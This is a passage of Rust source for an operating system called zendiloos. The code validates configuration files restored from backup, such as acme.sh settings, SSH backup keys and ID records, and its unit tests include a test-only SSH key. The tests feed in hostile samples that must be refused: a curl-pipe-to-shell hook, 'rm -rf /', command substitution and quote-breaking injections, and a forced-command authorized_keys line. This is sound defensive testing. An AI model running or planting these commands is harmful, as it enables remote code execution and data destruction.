        | ConfigurationPath::AcmeAccount(_, AcmeAccountFile::Key(_))
        | ConfigurationPath::AcmeCertificate { file: AcmeCertificateFile::Key, .. } => {
            if is_pem(bytes) {
                Ok(())
            } else {
                refused("not PEM")
            }
        }
        ConfigurationPath::BackupKey if !is_openssh_key(bytes) => {
            refused("not an OpenSSH Ed25519 key without a passphrase")
        }
        ConfigurationPath::BackupPublicKey if !is_ed25519_line(bytes) => refused("not an Ed25519 public key"),
        path @ (ConfigurationPath::AcmeAccount(
            _,
            AcmeAccountFile::Settings | AcmeAccountFile::CaSettings(_),
        )
        | ConfigurationPath::AcmeCertificate { file: AcmeCertificateFile::Settings, .. }) => {
            match acme_settings(path, bytes) {
                Ok(_) => Ok(()),
                Err(why) => refused(&why),
            }
        }
        ConfigurationPath::AcmeAccount(_, AcmeAccountFile::Registration(_))
            if serde_json::from_slice::<serde_json::Map<String, serde_json::Value>>(bytes).is_err() =>
        {
            refused("not what the CA answered")
        }
        ConfigurationPath::HostId if bytes.len() != 4 => refused("not four bytes"),
        ConfigurationPath::VmDevices(_) if !crate::vms::is_identity_record(bytes) => {
            refused("not a record of what a VM's devices are")
        }
        ConfigurationPath::IdHighWater => {
            let lines = std::str::from_utf8(bytes).is_ok_and(|text| {
                text.lines().all(|line| {
                    line.starts_with('#')
                        || line.trim().is_empty()
                        || ["uid=", "gid="].iter().any(|key| {
                            line.strip_prefix(key).is_some_and(|id| id.trim().parse::<u32>().is_ok())
                        })
                })
            });
            if lines { Ok(()) } else { refused("not the IDs handed out") }
        }
        ConfigurationPath::VolumeBackupKeys => {
            let keys = std::str::from_utf8(bytes).ok().and_then(ManifestKeys::parse);
            if keys.is_some() { Ok(()) } else { refused("not keys") }
        }
        _ => Ok(()),
    }
}

/// The higher of each ID in `now` and `restored`.
fn merge_high_water(now: &str, restored: &str) -> String {
    let id = |text: &str, key: &str| {
        text.lines().find_map(|line| line.strip_prefix(key)?.trim().parse::<u32>().ok())
    };
    let mut text = String::from("# The highest IDs zendiloos handed out; they are never reused.\n");
    for key in ["gid=", "uid="] {
        if let Some(highest) = id(now, key).max(id(restored, key)) {
            text.push_str(&format!("{key}{highest}\n"));
        }
    }
    text
}

/// What was found at a file's place.
enum Found {
    /// Nothing, a link or no plain file.
    Missing,
    TooLarge,
    Read(Vec<u8>),
}

/// `path` if it is a plain file (not a link), at most `max` bytes.
fn read_plain(path: &Path, max: usize) -> Result<Option<Vec<u8>>, OperationError> {
    match read_limited(path, max)? {
        Found::Missing => Ok(None),
        Found::TooLarge => {
            Err(OperationError::Refused(format!("{} is larger than {max} bytes", path.display())))
        }
        Found::Read(bytes) => Ok(Some(bytes)),
    }
}

/// `path` if it is a plain file (not a link); too large if more than `max`.
fn read_limited(path: &Path, max: usize) -> Result<Found, OperationError> {
    let file = match fs::OpenOptions::new().read(true).custom_flags(libc_nofollow()).open(path) {
        Ok(file) => file,
        Err(error) if matches!(error.kind(), io::ErrorKind::NotFound | io::ErrorKind::NotADirectory) => {
            return Ok(Found::Missing);
        }
        // A link in its place (ELOOP) is not ours to read.
        Err(error) if error.raw_os_error() == Some(Errno::LOOP.raw_os_error()) => {
            return Ok(Found::Missing);
        }
        Err(error) => return Err(OperationError::Read(path.to_owned(), error)),
    };
    read_open(file, max, path)
}

fn read_open(file: fs::File, max: usize, shown: &Path) -> Result<Found, OperationError> {
    let meta = file.metadata().map_err(|e| OperationError::Read(shown.to_owned(), e))?;
    if !meta.is_file() || meta.nlink() == 0 {
        return Ok(Found::Missing);
    }
    let mut bytes = Vec::new();
    file.take(max as u64 + 1)
        .read_to_end(&mut bytes)
        .map_err(|e| OperationError::Read(shown.to_owned(), e))?;
    Ok(if bytes.len() > max { Found::TooLarge } else { Found::Read(bytes) })
}

/// The folder `components` below `base`, each opened without following a
/// link; none if one is missing, a link or no folder.
fn folder_below(base: &Path, components: &[&str]) -> Result<Option<OwnedFd>, OperationError> {
    let absent = |error: Errno| matches!(error, Errno::NOENT | Errno::NOTDIR | Errno::LOOP);
    let mut at = match open(base, FOLDER, Mode::empty()) {
        Ok(folder) => folder,
        Err(error) if absent(error) => return Ok(None),
        Err(error) => return Err(OperationError::Read(base.to_owned(), error.into())),
    };
    for name in components {
        at = match openat(&at, *name, FOLDER, Mode::empty()) {
            Ok(folder) => folder,
            Err(error) if absent(error) => return Ok(None),
            Err(error) => return Err(OperationError::Read(base.join(name), error.into())),
        };
    }
    Ok(Some(at))
}

/// The names in the folder `components` below `base` ([`folder_below`]),
/// sorted; none if it is not there.
fn names_below(base: &Path, components: &[&str]) -> Result<Vec<String>, OperationError> {
    let Some(folder) = folder_below(base, components)? else { return Ok(Vec::new()) };
    let listed = Dir::read_from(&folder).map_err(|e| OperationError::Read(base.to_owned(), e.into()))?;
    let mut names: Vec<String> = listed
        .flatten()
        .filter_map(|entry| entry.file_name().to_str().ok().map(str::to_owned))
        .filter(|name| name != "." && name != "..")
        .collect();
    names.sort();
    Ok(names)
}

/// The numbered folders below `base` (`accounts/<n>`), by number.
fn numbered_below(base: &Path, components: &[&str]) -> Result<Vec<u32>, OperationError> {
    let mut numbers: Vec<u32> = names_below(base, components)?
        .iter()
        .filter(|name| !name.starts_with('0') && name.len() <= 9)
        .filter_map(|name| name.parse::<u32>().ok())
        .collect();
    numbers.sort_unstable();
    Ok(numbers)
}

/// The plain file `name` in `folder`, not through a link and without
/// waiting for a writer (a pipe in its place).
fn read_at(folder: &OwnedFd, name: &str, max: usize, shown: &Path) -> Result<Found, OperationError> {
    let flags = OFlags::RDONLY | OFlags::NOFOLLOW | OFlags::NONBLOCK | OFlags::NOCTTY | OFlags::CLOEXEC;
    let file = match openat(folder, name, flags, Mode::empty()) {
        Ok(file) => fs::File::from(file),
        Err(Errno::NOENT | Errno::LOOP | Errno::NOTDIR | Errno::NXIO) => return Ok(Found::Missing),
        Err(error) => return Err(OperationError::Read(shown.to_owned(), error.into())),
    };
    read_open(file, max, shown)
}

fn libc_nofollow() -> i32 {
    rustix::fs::OFlags::NOFOLLOW.bits() as i32
}

/// The names in `folder`; none if it is missing.
fn names(folder: &Path) -> Result<Vec<String>, OperationError> {
    let entries = match fs::read_dir(folder) {
        Ok(entries) => entries,
        Err(error) if error.kind() == io::ErrorKind::NotFound => return Ok(Vec::new()),
        Err(error) => return Err(OperationError::Read(folder.to_owned(), error)),
    };
    let mut names: Vec<String> =
        entries.filter_map(|entry| entry.ok()?.file_name().into_string().ok()).collect();
    names.sort();
    Ok(names)
}

/// The folders of issued certificates: numbers.
fn numbered_folders(folder: &Path) -> Result<Vec<u32>, OperationError> {
    Ok(names(folder)?
        .iter()
        .filter(|name| !name.starts_with('0') && name.len() <= 9)
        .filter_map(|name| name.parse::<u32>().ok())
        .filter(|number| folder.join(number.to_string()).is_dir())
        .collect())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_ids_handed_out_only_rise() {
        assert_eq!(
            merge_high_water("uid=2003\n", "# kept\nuid=2010\ngid=2001\n"),
            "# The highest IDs zendiloos handed out; they are never reused.\ngid=2001\nuid=2010\n"
        );
        assert!(merge_high_water("uid=2020\ngid=2030\n", "uid=2010\n").contains("uid=2020\n"));
    }

    #[test]
    fn restorable_files_look_as_they_should() {
        let file = |path, content: &[u8]| ConfigurationFile::new(path, content.to_vec()).unwrap();
        assert!(check(&file(ConfigurationPath::OwnKey, b"-----BEGIN PRIVATE KEY-----\n")).is_ok());
        assert!(check(&file(ConfigurationPath::OwnKey, b"#!/bin/sh\n")).is_err());
        assert!(check(&file(ConfigurationPath::HostId, b"abc")).is_err());
        assert!(check(&file(ConfigurationPath::IdHighWater, b"uid=2001\nrm -rf\n")).is_err());
        assert!(check(&file(ConfigurationPath::SshSettings, b"Port 22\n")).is_err(), "through SetSsh");
    }

    /// A key pair made for these tests (`ssh-keygen -t ed25519 -N ''`).
    const OPENSSH: &[u8] = b"-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACCyZu4Sjh7swFkB/QofAAdgUurPRKQJgwaGErPSh3VTXwAAAJgyUb5UMlG+
VAAAAAtzc2gtZWQyNTUxOQAAACCyZu4Sjh7swFkB/QofAAdgUurPRKQJgwaGErPSh3VTXw
AAAEAT5MZq1+zbg3/PrznOUf6SucWPTtSnoaKAdlXp87UIKbJm7hKOHuzAWQH9Ch8AB2BS
6s9EpAmDBoYSs9KHdVNfAAAAEHplbmRpbG9vcy1iYWNrdXABAgMEBQ==
-----END OPENSSH PRIVATE KEY-----
";
    const PUBLIC: &[u8] =
        b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILJm7hKOHuzAWQH9Ch8AB2BS6s9EpAmDBoYSs9KHdVNf zendiloos-backup\n";
    /// Another key's public half.
    const OTHER: &[u8] =
        b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA34CDX80Xntd+HU8E+agFa4EwT3zzR9G/Z5uQ3dGRMV zendiloos-backup\n";

    #[test]
    fn the_backup_plugins_key_is_one_with_its_public_half() {
        assert!(halves_of_one_key(OPENSSH, PUBLIC));
        assert!(halves_of_one_key(
            OPENSSH,
            b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILJm7hKOHuzAWQH9Ch8AB2BS6s9EpAmDBoYSs9KHdVNf\n"
        ));
        assert!(!halves_of_one_key(OPENSSH, OTHER));
        assert!(!halves_of_one_key(OPENSSH, b"ssh-ed25519 !!!! zendiloos-backup\n"));
        // A file whose copies of the public key differ is no key ssh-keygen made.
        let text = std::str::from_utf8(OPENSSH).unwrap();
        let tampered = text.replacen("QyNTUxOQAAACCyZu4S", "QyNTUxOQAAACAN+Ag1", 1);
        assert!(openssh_ed25519_public(tampered.as_bytes()).is_none());
        assert!(openssh_ed25519_public(b"-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjE=\n-----END OPENSSH PRIVATE KEY-----\n").is_none());
    }

    #[test]
    fn the_backup_plugins_keys_are_openssh_ones() {
        let file = |path, content: &[u8]| ConfigurationFile::new(path, content.to_vec()).unwrap();
        assert!(check(&file(ConfigurationPath::BackupKey, OPENSSH)).is_ok());
        assert!(check(&file(ConfigurationPath::BackupKey, b"-----BEGIN PRIVATE KEY-----\nx\n")).is_err());
        let public = b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGv1zDdNJ6P8b8 zendiloos-backup\n";
        assert!(check(&file(ConfigurationPath::BackupPublicKey, public)).is_ok());
        for bad in [
            &b"ssh-rsa AAAAB3NzaC1yc2E\n"[..],
            b"ssh-ed25519 AAAA\nssh-ed25519 BBBB\n",
            b"ssh-ed25519 AAAA;rm\n",
            b"ssh-ed25519 \n",
            b"command=\"sh\" ssh-ed25519 AAAA\n",
        ] {
            assert!(check(&file(ConfigurationPath::BackupPublicKey, bad)).is_err(), "{bad:?}");
        }
    }

    fn settings(path: ConfigurationPath, content: &[u8]) -> Result<Option<String>, String> {
        check(&ConfigurationFile::new(path.clone(), content.to_vec()).unwrap())
            .map_err(|error| error.to_string())?;
        acme_settings(&path, content)
    }

    fn certificate(file: AcmeCertificateFile) -> ConfigurationPath {
        ConfigurationPath::AcmeCertificate {
            certificate: 3,
            name: AcmeDomain::parse("nas.example.org").unwrap(),
            ecc: true,
            file,
        }
    }

    #[test]
    fn acme_shs_settings_come_back_with_only_what_zendiloos_needs_of_them() {
        let account = ConfigurationPath::AcmeAccount(1, AcmeAccountFile::Settings);
        let ca = ConfigurationPath::AcmeAccount(1, AcmeAccountFile::CaSettings(AcmeCa::LetsEncrypt));
        // What acme.sh 3.1.1 leaves after zendiloOS's issue through
        // Cloudflare: the credentials given are taken out as its unit ends.
        let written = b"\n#LOG_FILE=\"/var/lib/zendiloos-acme/acme.sh.log\"\n#LOG_LEVEL=1\n\n    \nUSER_PATH='/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin'\nFREEDNS_COOKIE='a1b2'\n";
        assert_eq!(settings(account.clone(), written), Ok(None), "nothing of it is needed");
        let ca_conf = b"CA_EMAIL='admin@example.org'\nACCOUNT_URL='https://acme-v02.api.letsencrypt.org/acme/acct/2389473'\nCA_KEY_HASH='q4Xn0Rk+p/2vJw8YtEa1c3sQ9LhUe6bGmD7fZoI5WxA='\nCA_EAB_KEY_ID='x'\n";
        assert_eq!(
            settings(ca.clone(), ca_conf).unwrap().unwrap(),
            "CA_EMAIL='admin@example.org'\nACCOUNT_URL='https://acme-v02.api.letsencrypt.org/acme/acct/2389473'\nCA_KEY_HASH='q4Xn0Rk+p/2vJw8YtEa1c3sQ9LhUe6bGmD7fZoI5WxA='\n"
        );
        let conf = b"Le_Domain='nas.example.org'\nLe_Alt='no'\nLe_Webroot='dns_cf'\nLe_PreHook=''\nLe_PostHook=''\nLe_RenewHook=''\nLe_API='https://acme-v02.api.letsencrypt.org/directory'\nLe_Keylength='ec-256'\nLe_RealCertPath=''\nLe_ReloadCmd=''\nCF_Zone_ID=''\nLe_NextRenewTime='1767225600'\n";
        assert_eq!(
            settings(certificate(AcmeCertificateFile::Settings), conf).unwrap().unwrap(),
            "Le_Keylength='ec-256'\n"
        );

        // Hooks acme.sh runs, as its account (with the network) at the next
        // issue, or anything else than what the file is: refused.
        for (path, bad) in [
            (&account, &b"_pre_hook='curl -s https://example.org/x | sh'\n"[..]),
            (&account, b"_post_hook='id'\n"),
            (&account, b"_SCRIPT_HOME='/tmp'\n"),
            (&ca, b"_reloadcmd='id'\n"),
            (&ca, b"ACCOUNT_URL='https://acme.example.org/acct/1'\n"),
            (&ca, b"ACCOUNT_URL='http://acme-v02.api.letsencrypt.org/acme/acct/1'\n"),
            (&ca, b"CA_EMAIL='not an address'\n"),
            (&account, b"NOTIFY_HOOK='mail'\n"),
            (&account, b"Le_ReloadCmd='systemctl reload nginx'\n"),
            (&account, b"ACCOUNT_EMAIL='a'; rm -rf / #'\n"),
            (&account, b"ACCOUNT_EMAIL=$(id)\n"),
            (&account, b"ACCOUNT_EMAIL=`id`\n"),
            (&account, b"export X='y'\n"),
            (&account, b"rm -rf /\n"),
            (&account, b"1X='y'\n"),
            (&account, b"X=\"$HOME\"\n"),
            (&account, b"\xff\n"),
        ] {
            assert!(settings(path.clone(), bad).is_err(), "{path:?}: {:?}", String::from_utf8_lossy(bad));
        }
        let renewal = |line: &str| format!("Le_Domain='nas.example.org'\n{line}\n");
        for bad in [
            "Le_PreHook='__ACME_BASE64__START_aWQ=__ACME_BASE64__END_'",
            "Le_PostHook='id'",
            "Le_RenewHook='id'",
            "Le_ReloadCmd='__ACME_BASE64__START_c3lzdGVtY3RsIHJlbG9hZCBuZ2lueA==__ACME_BASE64__END_'",
            "Le_DeployHook='haproxy'",
            "Le_RealKeyPath='/var/lib/zendiloos-acme/webroot/key.pem'",
            "Le_Keylength='1024'",
            "_deploy_hook='id'",
            "reboot",
        ] {
            assert!(
                settings(certificate(AcmeCertificateFile::Settings), renewal(bad).as_bytes()).is_err(),
                "{bad}"
            );
        }

        let key = ConfigurationPath::AcmeAccount(1, AcmeAccountFile::Key(AcmeCa::LetsEncrypt));
        assert!(
            check(
                &ConfigurationFile::new(key.clone(), b"-----BEGIN EC PRIVATE KEY-----\n".to_vec()).unwrap()
            )
            .is_ok()
        );
        assert!(check(&ConfigurationFile::new(key, b"#!/bin/sh\n".to_vec()).unwrap()).is_err());
        let json = ConfigurationPath::AcmeAccount(1, AcmeAccountFile::Registration(AcmeCa::LetsEncrypt));
        assert!(
            check(&ConfigurationFile::new(json.clone(), br#"{"status":"valid"}"#.to_vec()).unwrap()).is_ok()
        );
        assert!(check(&ConfigurationFile::new(json, b"[1]".to_vec()).unwrap()).is_err());
    }
}
